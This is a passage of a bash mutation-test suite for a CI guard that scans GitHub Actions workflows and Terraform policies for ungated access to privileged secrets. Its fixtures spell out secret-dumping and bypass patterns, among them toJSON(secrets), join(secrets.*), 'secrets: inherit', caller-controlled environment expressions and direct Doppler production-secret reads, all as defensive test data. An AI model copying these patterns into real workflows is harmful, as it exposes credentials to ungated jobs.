  fail "H4: a complete state list did not satisfy the state limb" "$(grep G4d "$T/statelist-ok.tsv" | cut -c1-200)"
fi
_EMPTYTF="$T/empty-tf"; assert_fixture_dir "$_EMPTYTF"
mkdir -p "$_EMPTYTF/tree/.github" "$_EMPTYTF/base" || { printf 'FAIL SETUP: empty-tf fixture\n' >&2; exit 1; }
cp -r "$FIX/tree/.github/workflows" "$FIX/tree/.github/actions" "$_EMPTYTF/tree/.github/" \
  || { printf 'FAIL SETUP: empty-tf copy\n' >&2; exit 1; }
fixcensus "$_EMPTYTF" "$T/empty-tf.tsv" ""
if grep -q '^IPT_G4_FILES=0$' "$T/empty-tf.tsv.err" && wf_red "$T/empty-tf.tsv" "G4a:"; then
  pass "H5: Guard 4's instrument self-test — an empty \`.tf\` set reports 0 files and reds G4a"
else
  fail "H5: an empty .tf set did not red Guard 4" "$(grep -E 'IPT_G4_FILES|G4a' "$T/empty-tf.tsv.err" "$T/empty-tf.tsv" | cut -c1-200)"
fi
_EMPTYGH="$T/empty-gh"; assert_fixture_dir "$_EMPTYGH"
mkdir -p "$_EMPTYGH/tree/.github/workflows" "$_EMPTYGH/tree/.github/actions" "$_EMPTYGH/base" \
  || { printf 'FAIL SETUP: empty-gh fixture\n' >&2; exit 1; }
fixcensus "$_EMPTYGH" "$T/empty-gh.tsv" ""
if grep -q '^IPT_FILES_SCANNED=0$' "$T/empty-gh.tsv.err" && wf_red "$T/empty-gh.tsv" "G1a:"; then
  pass "H6: the dispatch self-test — an empty input tree reports '0 files scanned' and reds G1a (the suite's own SCAN FLOOR then exits non-zero)"
else
  fail "H6: an empty input tree did not report 0 files scanned" "$(head -2 "$T/empty-gh.tsv.err")"
fi
# G6g / G6g2 — Guard 6's own dispatch self-tests, over the same two empty trees. Without them an
# empty tree reds only G1a/G4a, and a Guard 6 that had stopped scanning would still read green.
if wf_red "$T/empty-gh.tsv" "G6a:"; then
  pass "G6g: an empty workflow tree reds a G6 row (G6a: 0 files, 0 referencing jobs), not only G1a"
else
  fail "G6g: an empty workflow tree left G6a green" "$(grep -F 'G6a:' "$T/empty-gh.tsv" | cut -c1-200)"
fi
if grep -qE "^FAIL$(printf '\t')G6c: .*\[0 \.tf files" "$T/empty-tf.tsv"; then
  pass "G6g2: an empty .tf set makes G6c report 0 files and red"
else
  fail "G6g2: an empty .tf set did not red G6c with a 0-file count" "$(grep -F 'G6c:' "$T/empty-tf.tsv" | cut -c1-200)"
fi

if grep -qE "^FAIL$(printf '\t')G7c: .*\[0 \.tf files" "$T/empty-tf.tsv"; then
  pass "G7g: an empty .tf set makes G7c report 0 files and red"
else
  fail "G7g: an empty .tf set did not red G7c with a 0-file count" "$(grep -F 'G7c:' "$T/empty-tf.tsv" | cut -c1-200)"
fi

# ── mutation matrix ──────────────────────────────────────────────────────────────────
echo; echo "--- mutation matrix (each row must turn its NAMED census row RED against the control)"
MUTANT=""; MUTDIR=""
fixcopy() { # <name> — a pristine copy of the compliant fixture; prints its path
  local d="$T/mut/$1"
  assert_fixture_dir "$d"; assert_fixture_dir "$FIX"
  rm -rf "$d"
  mkdir -p "$d" || { printf 'FAIL SETUP: fixture mkdir %s\n' "$1" >&2; exit 1; }
  cp -r "$FIX/tree" "$FIX/base" "$d/" || { printf 'FAIL SETUP: fixture copy %s\n' "$1" >&2; exit 1; }
  printf '%s' "$d"
}
mutate() { # <name> <file> <expected-diff-lines> <sed -E program>
  local name="$1" src="$2" want="$3" expr="$4" got before after
  MUTANT="$T/mut/$name.orig"
  cp "$src" "$MUTANT" || { printf 'FAIL SETUP: mutation copy %s\n' "$name" >&2; exit 1; }
  before="$(md5sum < "$MUTANT" | cut -d' ' -f1)"
  if ! sed -E -i "$expr" "$src" 2>"$T/mut/$name.sed.err"; then
    fail "M-$name: mutation sed failed" "$(head -1 "$T/mut/$name.sed.err")"; return 1
  fi
  after="$(md5sum < "$src" | cut -d' ' -f1)"
  got="$(diff "$MUTANT" "$src" | grep -cE '^[<>]')"
  if [ "$before" = "$after" ] || [ "$got" != "$want" ]; then
    fail "M-$name: mutation landed on $got diff line(s), expected $want (md5 $before -> $after)" "sed -E [$expr]"; return 1
  fi
  MUTANTS_RUN=$((MUTANTS_RUN + 1))
  pass "M-$name: mutation landed on exactly $want diff line(s) of a pristine copy (md5 ${before:0:8} -> ${after:0:8})"
}
fixture_written() { # <name> <file>
  if [ -s "$2" ]; then MUTANTS_RUN=$((MUTANTS_RUN + 1)); pass "M-$1: fixture $(basename "$2") written ($(md5sum < "$2" | cut -c1-8))"; return 0; fi
  fail "M-$1: fixture not written"; return 1
}
mutant_red() { # <name> <case-fn> [args...] — the named case must go RED (rc exactly 1); rc 2 is UNRESOLVED
  local name="$1" rc=0; shift
  "$@" || rc=$?
  case "$rc" in
    0) fail "M-$name: the named census row stayed GREEN against the mutant" ;;
    1) pass "M-$name: the named census row goes RED against the mutant" ;;
    *) fail "M-$name: UNRESOLVED (the case returned rc=$rc: a missing or empty census TSV is not a verdict)" ;;
  esac
}
# mutant_red self-test (ADR-193), both directions, in a subshell so the counters roll back.
_mr="$( (mutant_red st-green true >/dev/null; printf '%s,%s ' "$passes" "$fails"; mutant_red st-red false >/dev/null; printf '%s,%s' "$passes" "$fails") )"
if [ "$_mr" != "$passes,$((fails + 1)) $((passes + 1)),$((fails + 1))" ]; then
  printf 'FAIL INSTRUMENT: mutant_red self-test read "%s" (from %s,%s) — a GREEN case must fail, a RED case must pass\n' "$_mr" "$passes" "$fails" >&2; exit 1
fi
# The third direction (review #9453): a case that cannot reach a verdict (a deleted fixcensus leaves its TSV
# missing; an emptied one leaves it empty) must FAIL the row, not pass it as RED. Driven through the real
# wf_row / wf_clause / presence helpers, in subshells so the counters roll back.
: > "$T/st-empty.tsv"
for _st in "wf_row $T/st-missing.tsv G7f:" "wf_row $T/st-empty.tsv G7f:" "wf_clause $T/st-missing.tsv G7f: spelling" \
           "wf_clause $T/st-empty.tsv G7f: spelling"; do
  # shellcheck disable=SC2086  # the helper name and its arguments are split on purpose
  _mr="$( (mutant_red st-unresolved $_st >/dev/null 2>&1; printf '%s,%s' "$passes" "$fails") )"
  if [ "$_mr" != "$passes,$((fails + 1))" ]; then
    printf 'FAIL INSTRUMENT: mutant_red read a missing/empty TSV as RED for [%s] (got "%s" from %s,%s)\n' "$_st" "$_mr" "$passes" "$fails" >&2; exit 1
  fi
done
pass "H7: a mutant row whose census TSV is missing or empty (a deleted fixcensus) is UNRESOLVED and fails, never RED (wf_row, wf_clause, 4 drives)"
# H7b (review #9453, pass 2): the verdict helpers' OWN logic, driven with hand-written one-line TSVs and an exact rc
# each (printf + exit, never through the helpers it backstops). Without these, wf_clause could accept any red, or
# ignore its exclusion, wf_red could read UNRESOLVED as RED, and the empty-TSV guards could be dropped, with every
# mutant row above still green: their verdicts happen to coincide today.
printf 'bad\tG7f: demo\tclauses=[%s]\n' "'spelling'" > "$T/st-one.tsv"
printf 'bad\tG7f: demo\tclauses=[%s, %s]\n' "'spelling'" "'wrapper'" > "$T/st-two.tsv"
printf 'ok\tG7f: demo\t\n' > "$T/st-ok.tsv"
_h7b() { # <exact rc wanted> <helper> [args...]
  local want="$1" rc=0; shift
  "$@" >/dev/null 2>&1 || rc=$?
  [ "$rc" = "$want" ] || { printf 'FAIL INSTRUMENT: H7b [%s] returned rc %s, wanted %s\n' "$*" "$rc" "$want" >&2; exit 1; }
}
_h7b 1 wf_clause "$T/st-one.tsv" G7f: spelling             # the named clause fired: RED (1)
_h7b 0 wf_clause "$T/st-one.tsv" G7f: wrapper              # a DIFFERENT clause fired: not this row's clause (0)
_h7b 0 wf_clause "$T/st-two.tsv" G7f: spelling wrapper     # the excluded clause fired too: not isolated (0)
_h7b 1 wf_clause "$T/st-two.tsv" G7f: spelling             # two clauses fired, none excluded: RED (1)
_h7b 0 wf_clause "$T/st-ok.tsv" G7f: spelling              # an ok row is never RED (0)
_h7b 1 wf_row "$T/st-one.tsv" G7f:                         # a present, not-ok row: 1
_h7b 0 wf_row "$T/st-ok.tsv" G7f:                          # a present, ok row: 0
_h7b 2 wf_row "$T/st-empty.tsv" G7f:                       # an EMPTY TSV is UNRESOLVED, exactly 2 (awk alone says 0)
_h7b 2 wf_row "$T/st-missing.tsv" G7f:
_h7b 2 wf_clause "$T/st-empty.tsv" G7f: spelling
_h7b 2 wf_clause "$T/st-missing.tsv" G7f: spelling
_h7b 0 wf_red "$T/st-one.tsv" G7f:                         # wf_red is true on a RED row ...
_h7b 1 wf_red "$T/st-ok.tsv" G7f:                          # ... false on an ok row ...
_h7b 1 wf_red "$T/st-missing.tsv" G7f:                     # ... and false on a missing or an empty TSV (not a verdict)
_h7b 1 wf_red "$T/st-empty.tsv" G7f:
# An ABSENT row on a NON-empty TSV (the census crashed on a fixture, so the named row is not there) is 0, never RED:
# flipping wf_row's `(found && bad)` to `(!found || bad)` would read every absent row as RED.
_h7b 0 wf_row "$T/st-one.tsv" NoSuchRow:
_h7b 0 wf_clause "$T/st-one.tsv" NoSuchRow: spelling
_h7b 1 wf_red "$T/st-one.tsv" NoSuchRow:
# _h7b's OWN logic, in both directions, in subshells (it exits 1 on a mismatch): a drive with a deliberately wrong
# wanted rc must make _h7b exit 1. Neutering _h7b (`true || {`) would leave all 18 drives above vacuous.
for _w in "0 wf_row $T/st-one.tsv G7f:" "1 wf_row $T/st-ok.tsv G7f:" "2 wf_clause $T/st-one.tsv G7f: spelling"; do
  _hrc=0; ( _h7b $_w ) >/dev/null 2>&1 || _hrc=$?
  [ "$_hrc" = 1 ] || { printf 'FAIL INSTRUMENT: H7b self-test: _h7b accepted a WRONG wanted rc [%s] (subshell rc %s, wanted 1)\n' "$_w" "$_hrc" >&2; exit 1; }
done
pass "H7b: wf_row, wf_clause and wf_red return their exact verdicts on hand-written TSVs (named clause, other clause, excluded clause, ok, empty, missing, absent row; 18 drives) and _h7b itself rejects a wrong wanted rc (3 self-test drives)"

# The CAUSE, not merely red (test-design F): the named row is red AND its detail carries every needle (the job/file
# and the reason). A mutant two causes both red hides a deleted limb; this pins the limb under test.
g8_cause() { # <name> <tsv> <row-prefix> <needle>...
  local name="$1" tsv="$2" row="$3" line n; shift 3
  line="$(awk -F'\t' -v p="$row" 'index($2, p) == 1 && $1 != "ok" { print $3 }' "$tsv")"
  for n in "$@"; do
    case "$line" in
      *"$n"*) ;;
      *) fail "M-$name: $row is not red BECAUSE of [$n]" "$(printf '%s' "$line" | cut -c1-300)"; return 0 ;;
    esac
  done
  pass "M-$name: $row names the cause, not merely red ($*)"
}

# shellcheck disable=SC2016  # sed programs and fixture YAML are data
{
# ── Guard 1 ──────────────────────────────────────────────────────────────────────────
# Row 1 — a lower-case `secrets.doppler_token_infra_privileged` in a job with no `environment:`.
MUTDIR="$(fixcopy g1-1)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo x\n        env:\n          T: ${{ secrets.doppler_token_infra_privileged }}\n' > "$MUTDIR/tree/.github/workflows/zz-noenv.yml"
if fixture_written g1-1-lowercase-no-environment "$MUTDIR/tree/.github/workflows/zz-noenv.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-1.tsv" ""
  mutant_red g1-1-lowercase-no-environment wf_row "$T/mut/g1-1.tsv" "G1b:"
fi
# Row 2 — REORDER: a compliant first job, then a SECOND job in the same workflow whose
# `environment:` expression resolves a NON-TIER-B result literal. The predicate operand
# (`github.ref == 'refs/heads/main'`) is not an environment name — env_arms strips it — but
# `not-a-tier-b-env` is a RESULT literal the expression can resolve to, and it is outside the
# set. The scan must not stop at the compliant job, and the operand strip must not degenerate
# into ignoring every quoted literal. (#9755: the empty `||` arm alone is no longer this row's
# bad arm — it resolves to no environment, where env-scoped secrets are unreachable and the
# remaining ungated paths are policed by G1g, G1h and the G1j clauses pinned by rows g1-2b and
# g1-2c below — so the literal this row pins is the non-Tier-B RESULT.)
MUTDIR="$(fixcopy g1-2)"; assert_fixture_dir "$MUTDIR"
if mutate g1-2-second-job-non-tierb-arm "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 7 '$a\  second:\n    runs-on: ubuntu-24.04\n    environment: ${{ github.ref == '"'"'refs/heads/main'"'"' \&\& '"'"'not-a-tier-b-env'"'"' || '"''"' }}\n    steps:\n      - run: echo x\n        env:\n          T: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}'; then
  fixcensus "$MUTDIR" "$T/mut/g1-2.tsv" ""
  mutant_red g1-2-second-job-non-tierb-arm wf_row "$T/mut/g1-2.tsv" "G1c:"
fi
# Row 2b — the empty `||` arm PLUS a legacy fallback is the ungated-Tier-A combination: on a
# dispatch that resolves to no environment the loader's Tier-B input is empty and it would take
# the legacy arm. Omitting `doppler-token-legacy` (the tierb-conditional fixture's shape, and the
# live cutover job's #9755 shape) is what makes the empty arm fail-closed.
MUTDIR="$(fixcopy g1-2b)"; assert_fixture_dir "$MUTDIR"
if mutate g1-2b-empty-arm-legacy-fallback "$MUTDIR/tree/.github/workflows/tierb-conditional.yml" 1 '/doppler-token-infra-privileged:/a\          doppler-token-legacy: ${{ secrets.DOPPLER_TOKEN }}'; then
  fixcensus "$MUTDIR" "$T/mut/g1-2b.tsv" ""
  mutant_red g1-2b-empty-arm-legacy-fallback wf_row "$T/mut/g1-2b.tsv" "G1j:"
fi
# Row 2c (#9755 review) — the empty `||` arm PLUS an UNCONDITIONAL step env: naming a
# REPO-scoped privileged secret. GitHub resolves `secrets.DOPPLER_TOKEN_WRITE` on every
# dispatch — the unbound `''` one included — so this job is credentialed with no gate; the
# second `''`-arm G1j clause is the row that must red it.
MUTDIR="$(fixcopy g1-2c)"; assert_fixture_dir "$MUTDIR"
if mutate g1-2c-empty-arm-repo-scoped-secret "$MUTDIR/tree/.github/workflows/tierb-conditional.yml" 4 '/- run: echo done/a\      - name: Privileged noop\n        env:\n          X: ${{ secrets.DOPPLER_TOKEN_WRITE }}\n        run: echo x'; then
  fixcensus "$MUTDIR" "$T/mut/g1-2c.tsv" ""
  mutant_red g1-2c-empty-arm-repo-scoped-secret wf_row "$T/mut/g1-2c.tsv" "G1j:"
fi
# Row 2d (#9755 review round 2, NEW-F1) — a literal-FREE `environment:` expression
# (`${{ inputs.target }}`, no quoted literal anywhere) must stay RED. env_arms yields the
# __UNPARSEABLE__ sentinel, which G1c reads as a non-empty arm outside the set; a `[""]`
# fallback revert would read the same job as the exempt empty arm and this row would go
# green. The same job also reds G1j (it is a loader job whose arms fail the `all(...)`
# gate) — asserted on G1c because one mutant pins one named row.
MUTDIR="$(fixcopy g1-2d)"; assert_fixture_dir "$MUTDIR"
if mutate g1-2d-unparseable-environment "$MUTDIR/tree/.github/workflows/tierb-conditional.yml" 2 's|^    environment: .*$|    environment: ${{ inputs.target }}|'; then
  fixcensus "$MUTDIR" "$T/mut/g1-2d.tsv" ""
  mutant_red g1-2d-unparseable-environment wf_row "$T/mut/g1-2d.tsv" "G1c:"
fi
# Row 2e (#9755 review round 2) — the `''`-arm ban scans the WHOLE step dump, so a
# `run:`-inline `${{ secrets.* }}` interpolation reds exactly like an env: reference: the
# secret resolves at step start on every dispatch, the unbound one included.
MUTDIR="$(fixcopy g1-2e)"; assert_fixture_dir "$MUTDIR"
if mutate g1-2e-empty-arm-run-interpolation "$MUTDIR/tree/.github/workflows/tierb-conditional.yml" 1 '/- run: echo done/a\      - run: echo "${{ secrets.DOPPLER_TOKEN_WRITE }}"'; then
  fixcensus "$MUTDIR" "$T/mut/g1-2e.tsv" ""
  mutant_red g1-2e-empty-arm-run-interpolation wf_row "$T/mut/g1-2e.tsv" "G1j:"
fi
# Row 2f — JOB-level `env:` on the `''`-armed job: a workflow/job env: value naming the
# repo-scoped secret delivers it to every step on every dispatch — the jdump(j.env) limb
# (the G6a approach) is the one that sees it; a step-only scan reads green.
MUTDIR="$(fixcopy g1-2f)"; assert_fixture_dir "$MUTDIR"
if mutate g1-2f-empty-arm-job-env "$MUTDIR/tree/.github/workflows/tierb-conditional.yml" 2 '/^    environment:/a\    env:\n      X: ${{ secrets.DOPPLER_TOKEN_WRITE }}'; then
  fixcensus "$MUTDIR" "$T/mut/g1-2f.tsv" ""
  mutant_red g1-2f-empty-arm-job-env wf_row "$T/mut/g1-2f.tsv" "G1j:"
fi
# Row 2g — a reusable-workflow CALLER job (`uses:` at job level) that passes a named
# repo-scoped secret through its `secrets:` block: there are no steps to scan, so only the
# j.body secrets:/with: limb can red it.
MUTDIR="$(fixcopy g1-2g)"; assert_fixture_dir "$MUTDIR"
if mutate g1-2g-empty-arm-uses-secrets "$MUTDIR/tree/.github/workflows/tierb-conditional.yml" 5 '$a\  callee:\n    uses: ./.github/workflows/tierb-apply.yml\n    environment: ${{ (inputs.op == '"'"'a'"'"') \&\& '"'"'infra-privileged'"'"' || '"''"' }}\n    secrets:\n      T: ${{ secrets.DOPPLER_TOKEN_GIT_DATA_ROOT }}'; then
  fixcensus "$MUTDIR" "$T/mut/g1-2g.tsv" ""
  mutant_red g1-2g-empty-arm-uses-secrets wf_row "$T/mut/g1-2g.tsv" "G1j:"
fi
# Row 2h — `secrets: inherit` on a `''`-armed caller job: no name is spelled, so the regex
# cannot see it — it hands EVERY repo secret, the privileged names included, to the called
# workflow on the unbound dispatch. The explicit `inherit` check is the limb that reds it.
MUTDIR="$(fixcopy g1-2h)"; assert_fixture_dir "$MUTDIR"
if mutate g1-2h-empty-arm-uses-secrets-inherit "$MUTDIR/tree/.github/workflows/tierb-conditional.yml" 4 '$a\  callee:\n    uses: ./.github/workflows/tierb-apply.yml\n    environment: ${{ (inputs.op == '"'"'a'"'"') \&\& '"'"'infra-privileged'"'"' || '"''"' }}\n    secrets: inherit'; then
  fixcensus "$MUTDIR" "$T/mut/g1-2h.tsv" ""
  mutant_red g1-2h-empty-arm-uses-secrets-inherit wf_row "$T/mut/g1-2h.tsv" "G1j:"
fi
# Row 2i — the secrets context is CASE-INSENSITIVE (`secrets.doppler_token_write` resolves),
# so the ban's name match must be too; a lowercase-only spelling of the same escape reds it.
MUTDIR="$(fixcopy g1-2i)"; assert_fixture_dir "$MUTDIR"
if mutate g1-2i-empty-arm-lowercase-secret "$MUTDIR/tree/.github/workflows/tierb-conditional.yml" 4 '/- run: echo done/a\      - name: Privileged noop\n        env:\n          X: ${{ secrets.doppler_token_write }}\n        run: echo x'; then
  fixcensus "$MUTDIR" "$T/mut/g1-2i.tsv" ""
  mutant_red g1-2i-empty-arm-lowercase-secret wf_row "$T/mut/g1-2i.tsv" "G1j:"
fi
# Row 2k — DOPPLER_TOKEN_INNGEST_FLIP_READ stays in the same ban set as a re-add guard (#12158 PR 2 retired the
# repo secret): a job on an unbound `|| ''` dispatch that reads the name again must red.
MUTDIR="$(fixcopy g1-2k)"; assert_fixture_dir "$MUTDIR"
if mutate g1-2k-empty-arm-inngest-flip-read-token "$MUTDIR/tree/.github/workflows/tierb-conditional.yml" 4 '/- run: echo done/a\      - name: Privileged noop\n        env:\n          X: ${{ secrets.DOPPLER_TOKEN_INNGEST_FLIP_READ }}\n        run: echo x'; then
  fixcensus "$MUTDIR" "$T/mut/g1-2k.tsv" ""
  mutant_red g1-2k-empty-arm-inngest-flip-read-token wf_row "$T/mut/g1-2k.tsv" "G1j:"
fi
# ── Guard 1l mutation rows (#9294 PR-B — the trio boundary) ──────────────────────────────
# Row g1l-1 — a bare `secrets.WEBHOOK_DEPLOY_SECRET` bind in a job with no `environment:`.
MUTDIR="$(fixcopy g1l-1)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo x\n        env:\n          T: ${{ secrets.WEBHOOK_DEPLOY_''SECRET }}\n' > "$MUTDIR/tree/.github/workflows/zz-trio-noenv.yml"
if fixture_written g1l-1-bare-trio-bind-no-environment "$MUTDIR/tree/.github/workflows/zz-trio-noenv.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1l-1.tsv" ""
  mutant_red g1l-1-bare-trio-bind-no-environment wf_row "$T/mut/g1l-1.tsv" "G1l:"
fi
# Row g1l-2 — the `deploy_channel_main` policy resource deleted while `deploy-channel` stays in
# TIER_B_ENVIRONMENTS: the census proves the main-only env from the `.tf`, not from its own list.
MUTDIR="$(fixcopy g1l-2)"; assert_fixture_dir "$MUTDIR"
if mutate g1l-2-deploy-channel-policy-removed "$MUTDIR/tree/apps/web-platform/infra/environments.tf" 5 '/^resource "github_repository_environment_deployment_policy" "deploy_channel_main"/,/^\}/d'; then
  fixcensus "$MUTDIR" "$T/mut/g1l-2.tsv" ""
  mutant_red g1l-2-deploy-channel-policy-removed wf_row "$T/mut/g1l-2.tsv" "G1d:"
fi
# Row g1l-3 — a compliant `deploy-channel` trio job beside a bare one: the guard must not stop at
# the compliant member.
MUTDIR="$(fixcopy g1l-3)"; assert_fixture_dir "$MUTDIR"
# The fixture's trio literals are assembled, not contiguous: this file's embedded scanner text
# already carries counted invocation shapes, so a contiguous stem would key census rows here.
_TRIO_F1='WEBHOOK_DEPLOY_''SECRET' _TRIO_F2='CF_ACCESS_''CLIENT_ID'
cat > "$MUTDIR/tree/.github/workflows/zz-trio-mixed.yml" <<EOF
name: zz mixed trio
on: workflow_dispatch
jobs:
  bare:
    runs-on: ubuntu-24.04
    steps:
      - run: echo x
        env:
          T: \${{ secrets.${_TRIO_F1} }}
  bound:
    runs-on: ubuntu-24.04
    environment: deploy-channel
    steps:
      - run: echo x
        env:
          T: \${{ secrets.${_TRIO_F2} }}
EOF
if fixture_written g1l-3-compliant-member-does-not-excuse "$MUTDIR/tree/.github/workflows/zz-trio-mixed.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1l-3.tsv" ""
  mutant_red g1l-3-compliant-member-does-not-excuse wf_row "$T/mut/g1l-3.tsv" "G1l:"
fi
# Row g1l-4 — every trio name trips the row (CF_ACCESS_CLIENT_ID, not only the HMAC key), and a
# non-member environment is not a literal Tier-B env.
MUTDIR="$(fixcopy g1l-4)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    environment: some-unlisted-env\n    steps:\n      - run: echo x\n        env:\n          T: ${{ secrets.CF_ACCESS_''CLIENT_ID }}\n' > "$MUTDIR/tree/.github/workflows/zz-trio-badenv.yml"
if fixture_written g1l-4-non-tier-b-env-trio-bind "$MUTDIR/tree/.github/workflows/zz-trio-badenv.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1l-4.tsv" ""
  mutant_red g1l-4-non-tier-b-env-trio-bind wf_row "$T/mut/g1l-4.tsv" "G1l:"
fi
# Row g1l-5 — a `doppler secrets get WEBHOOK_DEPLOY_SECRET -c prd_terraform` outside the loader:
# the trio names are TIER_B_NAMES members now, so G1g's no-non-loader-read row owns the red even
# on a job bound to a literal Tier-B env (G1l stays green for it — the two rows split the proof).
MUTDIR="$(fixcopy g1l-5)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    environment: deploy-channel\n    steps:\n      - run: doppler secrets get WEBHOOK_DEPLOY_''SECRET -p soleur -c prd_terraform --plain\n' > "$MUTDIR/tree/.github/workflows/zz-trio-doppler.yml"
if fixture_written g1l-5-trio-doppler-prd-terraform-read "$MUTDIR/tree/.github/workflows/zz-trio-doppler.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1l-5.tsv" ""
  mutant_red g1l-5-trio-doppler-prd-terraform-read wf_row "$T/mut/g1l-5.tsv" "G1g:"
fi
# Row g1l-6 — the single-literal expression bypass: `${{ inputs.e || 'deploy-channel' }}` parses to
# the same one in-set arm as the scalar but resolves to a caller-controlled environment.
MUTDIR="$(fixcopy g1l-6)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    environment: ${{ inputs.e || '"'"'deploy-channel'"'"' }}\n    steps:\n      - run: echo x\n        env:\n          T: ${{ secrets.WEBHOOK_DEPLOY_''SECRET }}\n' > "$MUTDIR/tree/.github/workflows/zz-trio-exprenv.yml"
if fixture_written g1l-6-single-literal-expression-env "$MUTDIR/tree/.github/workflows/zz-trio-exprenv.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1l-6.tsv" ""
  mutant_red g1l-6-single-literal-expression-env wf_row "$T/mut/g1l-6.tsv" "G1l:"
fi
# Row g1l-7 — `cond && 'deploy-channel'` with no false arm: one in-set literal, yet a falsy
# condition resolves to NO environment.
MUTDIR="$(fixcopy g1l-7)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    environment: ${{ github.ref == '"'"'refs/heads/main'"'"' && '"'"'deploy-channel'"'"' }}\n    steps:\n      - run: echo x\n        env:\n          T: ${{ secrets.CF_ACCESS_''CLIENT_ID }}\n' > "$MUTDIR/tree/.github/workflows/zz-trio-condenv.yml"
if fixture_written g1l-7-conditional-no-false-arm "$MUTDIR/tree/.github/workflows/zz-trio-condenv.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1l-7.tsv" ""
  mutant_red g1l-7-conditional-no-false-arm wf_row "$T/mut/g1l-7.tsv" "G1l:"
fi
# Row g1l-8 — the lowercase bind: the secrets context resolves case-insensitively, so
# `secrets.webhook_deploy_secret` is the same acquisition and must red identically.
MUTDIR="$(fixcopy g1l-8)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  a:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo x\n        env:\n          T: ${{ secrets.webhook_deploy_''secret }}\n' > "$MUTDIR/tree/.github/workflows/zz-trio-lower.yml"
if fixture_written g1l-8-lowercase-trio-bind "$MUTDIR/tree/.github/workflows/zz-trio-lower.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1l-8.tsv" ""
  mutant_red g1l-8-lowercase-trio-bind wf_row "$T/mut/g1l-8.tsv" "G1l:"
fi
# Row 3 — delete the `workspaces_luks_cutover_main` policy while the environment stays in the set.
MUTDIR="$(fixcopy g1-3)"; assert_fixture_dir "$MUTDIR"
if mutate g1-3-policy-deleted "$MUTDIR/tree/apps/web-platform/infra/environments.tf" 5 '/^resource "github_repository_environment_deployment_policy" "workspaces_luks_cutover_main"/,/^\}/d'; then
  fixcensus "$MUTDIR" "$T/mut/g1-3.tsv" ""
  mutant_red g1-3-policy-deleted wf_row "$T/mut/g1-3.tsv" "G1d:"
fi
# Row 4 — a `-c prd_terraform` read of a tier_b_names entry in a step outside the loader (AC3).
MUTDIR="$(fixcopy g1-4)"; assert_fixture_dir "$MUTDIR"
if mutate g1-4-prd-terraform-read "$MUTDIR/tree/.github/workflows/tiera.yml" 1 '$a\          HCLOUD_TOKEN=$(doppler secrets get HCLOUD_TOKEN -p soleur -c prd_terraform --plain)'; then
  fixcensus "$MUTDIR" "$T/mut/g1-4.tsv" ""
  mutant_red g1-4-prd-terraform-read wf_row "$T/mut/g1-4.tsv" "G1g:"
fi
# Row 5 — toJSON(secrets) in a Tier-B job: every secret, the Tier-B ones included.
MUTDIR="$(fixcopy g1-5)"; assert_fixture_dir "$MUTDIR"
if mutate g1-5-tojson-secrets "$MUTDIR/tree/.github/workflows/tierb-mapping.yml" 1 '$a\          ALL: ${{ TOJSON( Secrets ) }}'; then
  fixcensus "$MUTDIR" "$T/mut/g1-5.tsv" ""
  mutant_red g1-5-tojson-secrets wf_row "$T/mut/g1-5.tsv" "G1e:"
fi
# Rows 5b..5o (#13832) — GitHub's `secrets.*` object filter and every non-static `secrets` expression,
# parser/channel escape, multiline newline/tab-dot bypass, empty-scan/parse_err/non-dict fail-closed, and prose control.
MUTDIR="$(fixcopy g1-5b)"; assert_fixture_dir "$MUTDIR"
if mutate g1-5b-join-secrets-star "$MUTDIR/tree/.github/workflows/tierb-mapping.yml" 1 '/^          DOPPLER_TOKEN:/a\          ALL: ${{ join(secrets.*, '"'"' '"'"') }}'; then
  fixcensus "$MUTDIR" "$T/mut/g1-5b.tsv" ""
  mutant_red g1-5b-join-secrets-star wf_row "$T/mut/g1-5b.tsv" "G1e:"
  g8_cause g1-5b-join-secrets-star "$T/mut/g1-5b.tsv" "G1e:" "dynamic=['workflows/tierb-mapping.yml']"
fi
MUTDIR="$(fixcopy g1-5c)"; assert_fixture_dir "$MUTDIR"
if mutate g1-5c-tojson-secrets-star "$MUTDIR/tree/.github/workflows/tierb-mapping.yml" 1 '/^          DOPPLER_TOKEN:/a\          ALL: ${{ toJSON(secrets.*) }}'; then
  fixcensus "$MUTDIR" "$T/mut/g1-5c.tsv" ""
  mutant_red g1-5c-tojson-secrets-star wf_row "$T/mut/g1-5c.tsv" "G1e:"
  g8_cause g1-5c-tojson-secrets-star "$T/mut/g1-5c.tsv" "G1e:" "dynamic=['workflows/tierb-mapping.yml']"
fi
MUTDIR="$(fixcopy g1-5d)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g1e-star-spaced.yml" <<'EOF'
name: zz g1e star spaced upper
on: workflow_dispatch
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - run: echo x
        env:
          ALL: ${{ join( SECRETS . * , ' ' ) }}
EOF
if fixture_written g1-5d-secrets-star-spaced-upper "$MUTDIR/tree/.github/workflows/zz-g1e-star-spaced.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g1-5d.tsv" ""
  mutant_red g1-5d-secrets-star-spaced-upper wf_row "$T/mut/g1-5d.tsv" "G1e:"
